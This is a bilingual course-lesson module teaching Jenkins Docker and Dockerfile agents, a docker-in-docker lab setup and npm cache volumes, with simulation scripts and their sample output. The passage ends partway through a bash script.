/**
 * jenkins-gitlab-ci — Chapter 3 — Agents: Docker and Kubernetes / Chương 3 — Agent: Docker và Kubernetes
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-jenkins-gitlab-ci/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T13:00. GIỮ slug + title chương (seeder neo bằng chúng).
 */
import { SL } from './_slides.mjs';
export default {
  title: "Chapter 3 — Agents: Docker and Kubernetes|||Chương 3 — Agent: Docker và Kubernetes",
  description: "Mỗi build một môi trường sạch.",
  lessons: [
    {
      title: "3.1 — agent { docker } and dockerfile agents|||3.1 — agent { docker } và agent từ Dockerfile",
      slug: "jgc-3-1-docker-agent",
      type: "LESSON",
      isFreePreview: true,
      description: "Build LabFlow trong ảnh node:22 hoặc Maven, giữ cache npm/Maven bằng volume đúng quyền, và hiểu vì sao quyền docker.sock gần bằng quyền quản trị máy.",
      content: `${SL('jgc-03-1')}
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.1 · Docker agents</span>
<h2>agent { docker } gives every build a clean toolbox, but you must keep the cache and guard the Docker permission yourself</h2>
<p class="lead">This lesson answers: how to build LabFlow in exactly Node 22 (or Maven) without installing anything on the agent; when to use a ready-made image and when to write your own Dockerfile; how to keep the npm/Maven cache; and why whoever can give Docker orders holds almost the whole machine. Afterwards you can write <code>agent { docker }</code> and <code>agent { dockerfile }</code> and read the common permission errors.</p>

<p>First-week internship scene: project A needs Node 22, project B is still on Node 18, service C is Java and needs Maven. All three share a few build machines. If you install tools straight on the machine, every upgrade can turn all three red. Your mentor says: "make each pipeline run in a container". That is this lesson.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — container jobs</a> and <a href="/courses/docker/learn?lessonSlug=dk-7-1-ba-cach-gan">Docker 7.1 — Why containers forget</a>: steps can run <em>inside</em> an image, and anything written in a container is lost when the container is removed, unless it lives on a volume (storage managed by Docker) or a bind mount (a host folder attached). This lesson does not repeat that. It covers where Jenkins differs: a plugin builds the <code>docker run</code> command on <em>your</em> agent, using a Docker permission <em>you</em> have to grant.</p></div>

<p>You need: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>, agents and labels from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>, and the Jenkinsfile skeleton from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">lesson 2.1</a> (with <code>package-lock.json</code> committed).</p>

<h3>Analogy: a kitchen rented for one meal</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Agent (the working machine) = a building with power and water</span><span class="v">A real machine or a long-lived container that Jenkins sends work to.</span></div>
<div class="kv"><span class="k">Image = the blueprint of a kitchen</span><span class="v">It states which stove and which knives. Node 22 and Maven are two blueprints.</span></div>
<div class="kv"><span class="k">Build container = a kitchen set up for one meal</span><span class="v">Torn down afterwards. The next meal never eats the previous leftovers.</span></div>
<div class="kv"><span class="k">Workspace (working folder) = the table with the ingredients</span><span class="v">It belongs to the building and is carried into the kitchen. The kitchen goes, the table stays.</span></div>
<div class="kv"><span class="k">Cache volume = a shared pantry</span><span class="v">Rice and spices already bought are put back, so next time no shopping trip.</span></div>
<div class="kv"><span class="k">docker.sock (the door for ordering Docker around) = the master key</span><span class="v">Its holder can build any kitchen, including one that drills into the building's safe.</span></div>
</div>

<h3>The picture: four layers from Jenkins to your command</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller</span><span class="lz-v">Reads the Jenkinsfile, queues, picks an agent by label. No builds here.</span></div>
<div class="lz-layer"><span class="lz-k">Agent (label linux)</span><span class="lz-v">Holds the workspace. Has the <code>docker</code> command (the client, which sends orders).</span></div>
<div class="lz-layer"><span class="lz-k">Docker daemon (Docker's background service)</span><span class="lz-v">The part that actually creates containers. The client talks to it through <code>docker.sock</code> or over the network.</span></div>
<div class="lz-layer"><span class="lz-k">Build container</span><span class="lz-v">The image you chose. Every <code>sh</code> step runs in here, on the mounted workspace.</span></div>
</div>
<p>The beginner's mix-up: <code>agent { docker }</code> does <em>not</em> create a new agent out of thin air. You still need an agent connected to Jenkins that can use Docker. The image only replaces the <em>toolbox</em> for the steps.</p>

<h3>What the plugin does behind your back</h3>
<p>This syntax comes from the <strong>Docker Pipeline</strong> plugin (an extension), id <code>docker-workflow</code>. According to its source code, a Docker <code>agent</code> block goes through five steps:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Get an agent</span><span class="lz-d">By label, like any pipeline.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Prepare the image</span><span class="lz-d">Pull it, or build it from your Dockerfile.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">docker run … cat</span><span class="lz-d">Start a background container. <code>cat</code> waits forever so the container stays up.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">docker exec</span><span class="lz-d">Each <code>sh</code> step is sent into that waiting container.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">stop, then rm</span><span class="lz-d">At the end of the block the container is stopped and removed.</span></div>
</div>
<p>To <em>see</em> the command of step 3, we write a simulation that reads this lesson's own Jenkinsfile. Create the folder <code>jgc-lab/b31</code> and save this as <code>01-lenh-docker-run.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION: read the agent block of a Jenkinsfile and print the docker run command the Docker Pipeline plugin builds.
// Flag order follows jenkinsci/docker-workflow-plugin source (DockerClient.run, WithContainerStep).
import fs from 'node:fs';

const tep = process.argv[2] ?? 'Jenkinsfile.node';
const ma = fs.readFileSync(new URL(tep, import.meta.url), 'utf8');
const lay = (ten) =&gt; ma.match(new RegExp(&#96;&#92;&#92;b&#36;{ten} '([^']*)'&#96;))?.[1];

const anh = lay('image') ?? &#96;&lt;ảnh build từ &#36;{lay('dir') ?? '.'}/Dockerfile&gt;&#96;;
const args = lay('args');
const uid = '1000:1000'; // user jenkins in the jenkins/ssh-agent image
const ws = '/home/jenkins/agent/workspace/labflow';
const tam = &#96;&#36;{ws}@tmp&#96;;
const bien = lay('npm_config_cache') ?? ma.match(/npm_config_cache = '([^']*)'/)?.[1];

// kichBan (scenario): is the agent a container, and does the daemon know it
function lenh(kichBan) {
  const p = ['docker run -t -d', &#96;-u &#36;{uid}&#96;];
  if (args) p.push(args);
  p.push(&#96;-w &#36;{ws}&#96;);
  if (kichBan === 'cung-daemon') p.push('--volumes-from &lt;id container agent&gt;');
  else p.push(&#96;-v &#36;{ws}:&#36;{ws}:rw,z&#96;, &#96;-v &#36;{tam}:&#36;{tam}:rw,z&#96;);
  p.push(&#96;-e BUILD_NUMBER=******&#36;{bien ? ' -e npm_config_cache=******' : ''} …&#96;);
  p.push(&#96;&#36;{anh} cat&#96;);
  return p.join('&#92;n    ');
}

console.log('MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin');
console.log(&#96;== &#36;{tep}&#96;);
for (const [ten, k] of [
  ['A. agent chạy thẳng trên máy có Docker', 'may-that'],
  ['B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)', 'cung-daemon'],
  ['C. agent là container, daemon RIÊNG (dind) không biết nó', 'dind'],
]) {
  console.log(&#96;--- &#36;{ten}&#96;);
  console.log(&#96;  &#36;{lenh(k)}&#96;);
}
console.log('--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f');</code></pre>
<p>Put next to it the <code>Jenkinsfile</code> from the "agent from a Dockerfile" section below, then run <code>node 01-lenh-docker-run.mjs Jenkinsfile</code>. The output is in Vietnamese: first line "SIMULATION (not real Jenkins/Docker), flag order taken from the plugin source"; A = agent runs directly on a machine with Docker; B = agent is a container and the daemon KNOWS it (host docker.sock mounted); C = agent is a container, SEPARATE daemon (dind) does not know it; the last line says each <code>sh</code> step runs via docker exec, then stop and rm.</p>
<div class="out">MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin
== Jenkinsfile
--- A. agent chạy thẳng trên máy có Docker
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    --volumes-from &lt;id container agent&gt;
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- C. agent là container, daemon RIÊNG (dind) không biết nó
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f</div>
<p>The simulation keeps the <a href="https://github.com/jenkinsci/docker-workflow-plugin/blob/master/src/main/java/org/jenkinsci/plugins/docker/workflow/client/DockerClient.java">flag order found in the source code</a>. It <strong>ignores</strong>: most environment variables (the <code>…</code>), pulling/building the image, Windows. Four things worth reading:</p>
<table>
<thead><tr><th>In the command</th><th>Meaning</th><th>Consequence</th></tr></thead>
<tbody>
<tr><td><code>-u 1000:1000</code></td><td>Runs with the uid (user id number) and gid of the user on the agent, read with <code>id -u</code>, <code>id -g</code></td><td>Inside the container you are usually <em>not</em> root. The root of many permission errors.</td></tr>
<tr><td><code>args</code> inserted right after <code>-u</code></td><td>Your <code>args</code> string goes into the command as is</td><td>Whoever can edit the Jenkinsfile chooses <code>docker run</code> flags.</td></tr>
<tr><td><code>-v ws:ws</code> or <code>--volumes-from</code></td><td>The workspace is mounted at the <em>same path</em></td><td>Built files stay on the agent.</td></tr>
<tr><td><code>cat</code> at the end</td><td>The container's main command</td><td>An image whose ENTRYPOINT (fixed entry command) does not run the given command breaks.</td></tr>
</tbody>
</table>
<p>That last failure has a clear message in the source: <em>"The container started but didn't run the expected command"</em>. The message suggests adding <code>--entrypoint=''</code> to <code>args</code>. The image also needs a <code>sh</code> shell, because <code>sh</code> steps run inside it.</p>
<p>The difference between B and C: if the agent is a container, the plugin asks the daemon which volumes that container has. A separate daemon does not know it, the question fails, the plugin treats it as no volumes and falls back to <code>-v path:path</code>. The left-hand path is resolved <strong>on the daemon's file system</strong>, not the agent's. The plugin documentation says it plainly: the daemon and the agent must use the same file system. The lab below satisfies that with a shared volume.</p>

<h3>Prepare the lab: let the agent use Docker</h3>
<p>Lab 0.1 deliberately left Docker out of the agent. Now we add a <em>separate</em> daemon, <strong>dind</strong> (Docker in Docker, Docker running inside a container), following the idea of the Jenkins "installing with Docker" page. This way the Jenkins agent never holds your machine's <code>docker.sock</code>.</p>
<div class="callout danger"><p>That holds for the <em>Jenkins agent</em> only, not for the whole lab: the <code>compose.yaml</code> from lesson 0.1 already mounts your real machine's <code>/var/run/docker.sock</code> into the <code>runner</code> service (GitLab Runner). The runner holds that socket, so a job it accepts may reach your main daemon, how far depending on the runner configuration. Only let it run your own code.</p></div>
<div class="callout warn"><p><strong>Turn <code>agent2</code> off before this lesson.</strong> In <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a> you created <code>agent2</code>, which also carries the <code>linux</code> label. If it is still online, <code>label 'linux'</code> may send a Docker build there, where Docker, the dind settings or the shared <code>agent_workspace</code> volume are not guaranteed, and you get failures that come and go. Stop its process (Ctrl+C) or mark the node temporarily offline. To keep both online, add a <code>docker</code> label to <code>agent1</code> only and change <code>label 'linux'</code> to <code>label 'docker'</code> in this lesson's Jenkinsfiles.</p></div>
<p>Step 1: replace <code>jgc-lab/lab/agent/Dockerfile</code> with this version. New are the <code>FROM docker:…-cli</code> line and the last two <code>COPY</code> lines (the client and buildx, the image builder):</p>
<pre><code class="language-text">FROM docker:29.10.1-cli AS docker-cli
FROM node:22-bookworm-slim AS node

FROM jenkins/ssh-agent:9.9.0-jdk21
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends git curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
COPY --from=node /usr/local/bin/node /usr/local/bin/node
COPY --from=node /usr/local/lib/node_modules /usr/local/lib/node_modules
RUN ln -s /usr/local/lib/node_modules/npm/bin/npm-cli.js /usr/local/bin/npm
COPY --from=docker-cli /usr/local/bin/docker /usr/local/bin/docker
COPY --from=docker-cli /usr/local/libexec/docker/cli-plugins/docker-buildx /usr/local/libexec/docker/cli-plugins/docker-buildx</code></pre>
<p>Step 2: create <code>jgc-lab/lab/compose.docker.yaml</code>. It is a file <em>layered on top of</em> the lab's <code>compose.yaml</code>:</p>
<pre><code class="language-yaml">services:
  dind:
    image: docker:29.10.1-dind
    privileged: true
    restart: unless-stopped
    environment:
      DOCKER_TLS_CERTDIR: /certs
    volumes:
      - docker_certs:/certs/client
      - agent_workspace:/home/jenkins/agent
      - dind_data:/var/lib/docker
    networks:
      default:
        aliases: [docker]

  agent:
    environment:
      DOCKER_HOST: tcp://docker:2376
      DOCKER_CERT_PATH: /certs/client
      DOCKER_TLS_VERIFY: "1"
    volumes:
      - docker_certs:/certs/client:ro
      - agent_workspace:/home/jenkins/agent
    depends_on: [dind]

volumes:
  docker_certs:
  agent_workspace:
  dind_data:</code></pre>
<table>
<thead><tr><th>Line</th><th>Why</th></tr></thead>
<tbody>
<tr><td><code>privileged: true</code> (privileged mode)</td><td>The Jenkins page states that Docker in Docker currently requires privileged access. It is a very large power; see the docker.sock section.</td></tr>
<tr><td><code>aliases: [docker]</code> + <code>DOCKER_HOST</code></td><td>The agent reaches the daemon by the name <code>docker</code> over TLS (encrypted, both sides check certificates).</td></tr>
<tr><td><code>docker_certs</code></td><td>dind generates the certificates; the agent only reads them (<code>:ro</code>).</td></tr>
<tr><td><code>agent_workspace</code> on both</td><td>Same path <code>/home/jenkins/agent</code>, so <code>-v ws:ws</code> points at the right files.</td></tr>
<tr><td><code>dind_data</code></td><td>Keeps images and cache volumes when the dind container is recreated.</td></tr>
</tbody>
</table>
<p>Step 3: save <code>bat-docker.sh</code> in <code>jgc-lab/lab</code> and run <code>bash bat-docker.sh</code> (Windows: inside WSL). Its Vietnamese echo lines ask "can the agent user talk to the dind daemon?" and "can user jenkins write to the working folder?":</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Run inside jgc-lab/lab. Also starts a separate Docker daemon (dind) for the agent.
set -euo pipefail
export COMPOSE_FILE=compose.yaml:compose.docker.yaml

docker compose up -d --build
docker compose ps
echo "--- agent (user jenkins) nói chuyện được với daemon dind?"
docker compose exec --user jenkins agent docker version
echo "--- user jenkins ghi được vào thư mục làm việc?"
docker compose exec --user jenkins agent sh -c 'touch /home/jenkins/agent/.ghi-thu &amp;&amp; ls -ld /home/jenkins/agent'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not use Docker for this course) — on your machine you should see:</strong> <code>docker compose ps</code> lists an extra <code>dind</code> service; <code>docker version</code> prints both a Client and a Server part; <code>ls -ld</code> shows the folder owned by <code>jenkins</code>. If <code>touch</code> is refused, run <code>docker compose exec agent chown 1000:1000 /home/jenkins/agent</code>. The agent container was recreated, so the <strong>host key changed</strong>: paste the new one into node <code>agent1</code> as in lesson 0.1. dind takes a moment to start: if the first command cannot reach the daemon, wait and run the script again. From now on, <code>export COMPOSE_FILE</code> as the script does before every <code>docker compose up</code>; forget it and the agent is recreated without the Docker settings. Finally go to Manage Jenkins → Plugins and install <strong>Docker Pipeline</strong>. <strong>Done when:</strong> <code>agent1</code> is online and <code>docker version</code> reports no error.</p></div>
<p>Before publishing I checked the files with <code>05-kiem.mjs</code> (reads the YAML with js-yaml, runs shellcheck). Real output; the Vietnamese lines say: compose file parsed with its top-level keys; services; shared workspace volume; privileged service; number of services publishing a port; 0 shellcheck warnings:</p>
<div class="out">compose.docker.yaml đọc được; khoá cấp cao: services, volumes
dịch vụ: dind, agent
volume workspace dùng chung: dind + agent
dịch vụ chạy privileged: dind
dịch vụ công bố cổng ra máy: 0
shellcheck bat-docker.sh, 03-cache-khong-ghi-duoc.sh: 0 cảnh báo</div>

<h3>Try it step 1: build inside the node:22 image</h3>
<p>This is the shortest way. Create the branch <code>bai-3-1</code> in the LabFlow repo and replace <code>Jenkinsfile</code> with the following (also save a copy named <code>Jenkinsfile.node</code> in <code>b31</code>):</p>
<pre><code class="language-text">pipeline {
  agent {
    docker {
      image 'node:22-bookworm-slim'
      label 'linux'
    }
  }
  stages {
    stage('Moi truong') {
      steps {
        sh 'id; echo "HOME=$HOME"; node --version; pwd'
      }
    }
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<p>Same simulation, <code>node 01-lenh-docker-run.mjs Jenkinsfile.node</code>: there is no <code>args</code>, so no cache is mounted.</p>
<div class="out">MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin
== Jenkinsfile.node
--- A. agent chạy thẳng trên máy có Docker
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    --volumes-from &lt;id container agent&gt;
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- C. agent là container, daemon RIÊNG (dind) không biết nó
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f</div>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> a log line starting the container; the first stage prints <code>uid=1000</code>, a <code>HOME</code> and a v22 Node; the Test stage is green. The <strong>Smoke stage is red</strong>, because <code>ci/smoke.sh</code> needs <code>curl</code> and the <code>-slim</code> image does not ship it. <strong>Done when:</strong> you find in the Console Output the line saying <code>curl</code> was not found.</p></div>
<p>It is a good error to meet once: an image has exactly what the image has. Tools on the agent (the lab agent does have <code>curl</code>) do <em>not</em> follow into the container.</p>
<p>The options you will see in projects, as listed on the Pipeline Syntax page:</p>
<table>
<thead><tr><th>Option</th><th>What it does</th><th>Available in</th></tr></thead>
<tbody>
<tr><td><code>image</code></td><td>Name of the image to run</td><td>docker</td></tr>
<tr><td><code>dir</code>, <code>filename</code></td><td>Folder holding the Dockerfile, file name if not <code>Dockerfile</code></td><td>dockerfile</td></tr>
<tr><td><code>additionalBuildArgs</code></td><td>Extra flags for <code>docker build</code></td><td>dockerfile</td></tr>
<tr><td><code>label</code></td><td>Run on an agent with this label</td><td>both</td></tr>
<tr><td><code>args</code></td><td>Flags passed straight to <code>docker run</code></td><td>both</td></tr>
<tr><td><code>reuseNode</code></td><td>On a stage-level agent: reuse the pipeline's node and workspace. Default <code>false</code></td><td>both</td></tr>
<tr><td><code>registryUrl</code>, <code>registryCredentialsId</code></td><td>A private registry (image store) and the login for it</td><td>both</td></tr>
<tr><td><code>alwaysPull</code></td><td>Pull again even if the machine already has the image</td><td>docker</td></tr>
</tbody>
</table>
<p>Pin image versions. A bare <code>node</code> means <code>latest</code>: one version today, another next month. To be stricter, pin the digest (hash of the image content), see <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>.</p>

<h3>Try it step 2: an agent from a Dockerfile</h3>
<p>When a ready-made image lacks something, do not <code>apt-get install</code> inside the pipeline (you are not root, and it would reinstall every time). Write a Dockerfile <em>for CI</em>, separate from the one that packages the app. The file <code>ci-agent/Dockerfile</code>:</p>
<pre><code class="language-text">FROM node:22-bookworm-slim
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
RUN mkdir -p /npm-cache &amp;&amp; chown 1000:1000 /npm-cache</code></pre>
<p>And the <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent {
    dockerfile {
      dir 'ci-agent'
      label 'linux'
      args '-v labflow-npm:/npm-cache'
    }
  }
  environment {
    npm_config_cache = '/npm-cache'
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<table>
<thead><tr><th>Line</th><th>In plain words</th></tr></thead>
<tbody>
<tr><td><code>dir 'ci-agent'</code></td><td>The Dockerfile is in this folder. A small folder builds fast and does not drag in the whole repo.</td></tr>
<tr><td><code>args '-v labflow-npm:/npm-cache'</code></td><td>Mount the volume named <code>labflow-npm</code>. Docker creates it if missing.</td></tr>
<tr><td><code>npm_config_cache</code></td><td>npm reads every variable starting with <code>npm_config_</code> as configuration, so the cache moves to <code>/npm-cache</code>.</td></tr>
<tr><td><code>chown 1000:1000</code></td><td>Lets the agent's uid write. A company agent with another uid needs the number from <code>id -u</code>.</td></tr>
</tbody>
</table>
<p>According to the Pipeline Syntax page, <code>agent { dockerfile }</code> needs a Jenkinsfile loaded from Git (Multibranch, or "Pipeline script from SCM"), because Jenkins needs the code to build the image. The short form <code>agent { dockerfile true }</code> takes the <code>Dockerfile</code> at the repo root, which is LabFlow's app-packaging <code>Dockerfile</code>: that image uses <code>USER node</code> and sets <code>NODE_ENV=production</code>, not what you want for running tests.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> the first time the log shows image build steps; both Test and Smoke are green. On the second run the image layers come from the daemon's cache. LabFlow has no dependencies yet, so <code>npm ci</code> downloads almost nothing; the cache measurement is in the next section. <strong>Done when:</strong> two green builds in a row, and <code>docker compose exec --user jenkins agent docker volume ls</code> lists <code>labflow-npm</code>.</p></div>

<h3>Cache: why every build downloads again</h3>
<p>A clean container is the advantage, but it is clean of cache too. According to the npm documentation the default cache is <code>~/.npm</code>; that <code>~</code> is inside the container and dies with it. <code>npm ci</code> also removes an existing <code>node_modules</code> before installing, so the thing worth keeping is the <strong>download cache</strong>, not <code>node_modules</code>.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">No volume</div><div class="lz-nsub">new container → empty cache → download from the registry → container removed, cache gone</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Volume, first time</div><div class="lz-nsub">empty cache → download from the registry → written to the volume</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Volume, next time</div><div class="lz-nsub">new container, old volume → taken from the cache, checked against the hash in the lockfile</div></div></div>
</div>
<p>You can measure it right now without Docker: <strong>real npm</strong> and a fake registry on your own machine, each "build" being a fresh workspace. "A new container without a volume" is played by a new cache folder. The file <code>02-cache-npm.mjs</code>:</p>
<pre><code class="language-javascript">// REAL npm + a FAKE registry on 127.0.0.1: count package downloads with and without keeping the cache.
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const chay = promisify(execFile);
const CONG = 20420;
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc31-'));
const thu = (...p) =&gt; { const d = path.join(goc, ...p); fs.mkdirSync(d, { recursive: true }); return d; };
for (const f of ['npmrc-user', 'npmrc-global']) fs.writeFileSync(path.join(goc, f), '');

// Clean environment: ignore the machine's real npm config, no outside network
const env = {
  PATH: process.env.PATH, HOME: thu('home'),
  npm_config_userconfig: path.join(goc, 'npmrc-user'),
  npm_config_globalconfig: path.join(goc, 'npmrc-global'),
  npm_config_registry: &#96;http://127.0.0.1:&#36;{CONG}/&#96;,
  npm_config_audit: 'false', npm_config_fund: 'false', npm_config_update_notifier: 'false',
};
const npm = (args, cwd) =&gt; chay('npm', args, { cwd, env, timeout: 15000 });

// 1. Pack a tiny library
const lib = thu('lib');
fs.writeFileSync(path.join(lib, 'package.json'), JSON.stringify({ name: 'lich-lab', version: '1.0.0' }));
fs.writeFileSync(path.join(lib, 'index.js'), 'module.exports = () =&gt; "A1";&#92;n');
const { stdout } = await npm(['pack', '--pack-destination', thu('goi')], lib);
const tgz = fs.readFileSync(path.join(goc, 'goi', stdout.trim().split('&#92;n').pop()));
const integrity = 'sha512-' + crypto.createHash('sha512').update(tgz).digest('base64');

// 2. Fake registry, count requests for .tgz files
let soTai = 0;
const registry = http.createServer((req, res) =&gt; {
  if (req.url.endsWith('.tgz')) { soTai++; res.end(tgz); return; }
  res.setHeader('content-type', 'application/json');
  res.end(JSON.stringify({
    name: 'lich-lab', 'dist-tags': { latest: '1.0.0' },
    versions: { '1.0.0': { name: 'lich-lab', version: '1.0.0',
      dist: { tarball: &#96;http://127.0.0.1:&#36;{CONG}/lich-lab/-/lich-lab-1.0.0.tgz&#96;, integrity } } },
  }));
});
await new Promise((ok) =&gt; registry.listen(CONG, '127.0.0.1', ok));

try {
  // 3. A project depending on that library; create the lockfile once
  const mau = thu('mau');
  fs.writeFileSync(path.join(mau, 'package.json'),
    JSON.stringify({ name: 'thu', version: '1.0.0', dependencies: { 'lich-lab': '1.0.0' } }));
  await npm(['install', '--package-lock-only', '--cache', thu('cache-tao-khoa')], mau);

  // One "build" = a clean copy of the project (new workspace), then npm ci
  let so = 0;
  async function build(cache) {
    const ws = thu(&#96;ws&#36;{++so}&#96;);
    for (const f of ['package.json', 'package-lock.json']) fs.copyFileSync(path.join(mau, f), path.join(ws, f));
    const truoc = soTai;
    await npm(['ci', '--cache', cache], ws);
    return soTai - truoc;
  }

  console.log('--- không volume: mỗi container bắt đầu với cache rỗng');
  for (const i of [1, 2, 3]) console.log(&#96;build &#36;{i}: tải &#36;{await build(thu(&#96;container-moi-&#36;{i}&#96;))} gói&#96;);
  console.log('--- có volume: ba build dùng chung một thư mục cache');
  const volume = thu('volume-labflow-npm');
  for (const i of [1, 2, 3]) console.log(&#96;build &#36;{i}: tải &#36;{await build(volume)} gói&#96;);
  console.log(&#96;tổng số lần registry bị hỏi tệp .tgz: &#36;{soTai}&#96;);
} finally {
  registry.close();
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 02-cache-npm.mjs</code> (macOS, Linux or WSL; uses port 20420). Measured on the authoring machine (macOS arm64, Node 26.8.1, npm 11.19.0). In the output "không volume" = no volume, "có volume" = with a volume, "tải N gói" = downloaded N packages, the last line is the total number of tarball requests:</p>
<div class="out">--- không volume: mỗi container bắt đầu với cache rỗng
build 1: tải 1 gói
build 2: tải 1 gói
build 3: tải 1 gói
--- có volume: ba build dùng chung một thư mục cache
build 1: tải 1 gói
build 2: tải 0 gói
build 3: tải 0 gói
tổng số lần registry bị hỏi tệp .tgz: 4</div>
<p>Without a volume every build downloads. With one, it downloads once. There is only one tiny package here, so we count <em>downloads</em>, not seconds. How much faster your project gets must be measured on that project.</p>
<p>Three things come with it:</p>
<ul>
<li>The volume lives on <em>that agent's daemon</em>. A build that lands on another agent meets another cache.</li>
<li>A cache is not an artifact (a result file): deleting it may only slow the build, never make it wrong. See <a href="/courses/github-actions/learn?lessonSlug=ga-5-1-cache-mua-gi">GitHub Actions 5.1</a>.</li>
<li>Any job that can mount the volume can <em>write</em> to it. Do not let builds of untrusted code share a cache with release builds.</li>
</ul>

<h3>Permission errors on the cache volume</h3>
<p>Many people simply add <code>args '-v labflow-npm:/npm-cache'</code> to the ready-made <code>node</code> image. The folder <code>/npm-cache</code> does not exist in that image, so the new volume belongs to <code>root</code>. The build runs as uid 1000 and cannot write. We reproduce this <em>kind</em> of error with a folder whose write permission is removed (not with Docker), file <code>03-cache-khong-ghi-duoc.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Reproduce the KIND of error "volume owned by root, build runs as a normal uid" without Docker:
# give npm a cache folder the current user cannot write to.
set -euo pipefail
tam="$(mktemp -d)"
trap 'chmod -R u+w "$tam"; rm -rf "$tam"' EXIT
cd "$tam"
: &gt; npmrc-user
: &gt; npmrc-global
export npm_config_userconfig="$tam/npmrc-user" npm_config_globalconfig="$tam/npmrc-global"
